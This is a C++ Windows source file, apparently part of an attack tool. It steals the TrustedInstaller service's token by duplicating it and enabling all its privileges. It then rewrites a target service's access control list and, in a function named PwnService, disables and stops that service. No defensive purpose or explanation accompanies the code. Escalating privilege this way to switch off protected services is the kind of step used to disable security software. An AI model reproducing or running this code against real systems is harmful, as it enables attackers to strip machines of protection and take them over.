#include "pch.h"
#include "ti_token.h"
#include "token_utils.h"
#include <tlhelp32.h>
#include <winsvc.h>
#include <aclapi.h>

namespace {

DWORD GetPidByName(const std::wstring& processName) {
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) return 0;
    DWORD pid = 0;
    if (Process32FirstW(hSnapshot, &pe32)) {
        do {
            if (processName == pe32.szExeFile) {
                pid = pe32.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnapshot, &pe32));
    }
    CloseHandle(hSnapshot);
    return pid;
}

bool StartTrustedInstallerService() {
    SC_HANDLE hSCManager = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!hSCManager) return false;

    SC_HANDLE hService = OpenServiceW(
        hSCManager,
        L"TrustedInstaller",
        SERVICE_START | SERVICE_QUERY_STATUS);
    if (!hService) {
        CloseServiceHandle(hSCManager);
        return false;
    }

    SERVICE_STATUS_PROCESS ssp;
    DWORD bytesNeeded;
    if (QueryServiceStatusEx(
        hService,
        SC_STATUS_PROCESS_INFO,
        (LPBYTE)&ssp,
        sizeof(SERVICE_STATUS_PROCESS),
        &bytesNeeded)) {
        if (ssp.dwCurrentState != SERVICE_RUNNING) {
            StartService(hService, 0, NULL);
            Sleep(2000);
        }
    }

    CloseServiceHandle(hService);
    CloseServiceHandle(hSCManager);
    return true;
}

} // namespace

HANDLE GetTrustedInstallerToken() {
    if (!StartTrustedInstallerService()) {
        return NULL;
    }

    DWORD pid = GetPidByName(L"TrustedInstaller.exe");
    if (pid == 0) {
        return NULL;
    }

    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
    if (!hProcess) return NULL;

    HANDLE hToken = NULL;
    OpenProcessToken(hProcess, TOKEN_DUPLICATE | TOKEN_QUERY, &hToken);

    HANDLE hNewToken = NULL;
    if (hToken) {
        DuplicateTokenEx(
            hToken,
            MAXIMUM_ALLOWED,
            NULL,
            SecurityImpersonation,
            TokenPrimary,
            &hNewToken);

        if (hNewToken) {
            EnableAllPrivilegesForToken(hNewToken);
        }
        CloseHandle(hToken);
    }

    CloseHandle(hProcess);
    return hNewToken;
}

bool GrantSystemFullAccess(const std::wstring& serviceName) {
    bool result = false;
    SC_HANDLE hSCManager = NULL;
    SC_HANDLE hService = NULL;
    PACL pOldDACL = NULL;
    PACL pNewDACL = NULL;
    PSECURITY_DESCRIPTOR pSD = NULL;
    PSID pSidSystem = NULL;
    SID_IDENTIFIER_AUTHORITY SIDAuthNT = SECURITY_NT_AUTHORITY;
    EXPLICIT_ACCESS ea = { 0 };
    DWORD dwRes = 0;

    hSCManager = OpenSCManager(NULL, NULL, SC_MANAGER_CONNECT);
    if (!hSCManager) {
        return false;
    }

    hService = OpenServiceW(hSCManager, serviceName.c_str(), READ_CONTROL | WRITE_DAC);
    if (!hService) {
        goto CleanupAccess;
    }

    if (GetSecurityInfo(
        hService,
        SE_SERVICE,
        DACL_SECURITY_INFORMATION,
        NULL,
        NULL,
        &pOldDACL,
        NULL,
        &pSD) != ERROR_SUCCESS) {
        goto CleanupAccess;
    }

    if (!AllocateAndInitializeSid(
        &SIDAuthNT,
        1,
        SECURITY_LOCAL_SYSTEM_RID,
        0, 0, 0, 0, 0, 0, 0,
        &pSidSystem)) {
        goto CleanupAccess;
    }

    ea.grfAccessPermissions = SERVICE_ALL_ACCESS;
    ea.grfAccessMode = GRANT_ACCESS;
    ea.grfInheritance = NO_INHERITANCE;
    ea.Trustee.TrusteeForm = TRUSTEE_IS_SID;
    ea.Trustee.TrusteeType = TRUSTEE_IS_USER;
    ea.Trustee.ptstrName = (LPTSTR)pSidSystem;

    dwRes = SetEntriesInAcl(1, &ea, pOldDACL, &pNewDACL);
    if (dwRes != ERROR_SUCCESS) {
        goto CleanupAccess;
    }

    if (SetSecurityInfo(
        hService,
        SE_SERVICE,
        DACL_SECURITY_INFORMATION,
        NULL,
        NULL,
        pNewDACL,
        NULL) != ERROR_SUCCESS) {
        goto CleanupAccess;
    }

    result = true;

CleanupAccess:
    if (pSidSystem) FreeSid(pSidSystem);
    if (pSD) LocalFree(pSD);
    if (pNewDACL) LocalFree(pNewDACL);
    if (hService) CloseServiceHandle(hService);
    if (hSCManager) CloseServiceHandle(hSCManager);
    return result;
}

void PwnService(const std::wstring& serviceName) {
    SC_HANDLE hSCManager = OpenSCManager(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!hSCManager) return;

    SC_HANDLE hService = OpenServiceW(hSCManager, serviceName.c_str(), SERVICE_ALL_ACCESS);

    if (hService) {
        ChangeServiceConfig(
            hService,
            SERVICE_NO_CHANGE,
            SERVICE_DISABLED,
            SERVICE_NO_CHANGE,
            NULL, NULL, NULL, NULL, NULL, NULL, NULL);

        SERVICE_STATUS status;
        ControlService(hService, SERVICE_CONTROL_STOP, &status);
        CloseServiceHandle(hService);
    }
    CloseServiceHandle(hSCManager);
}
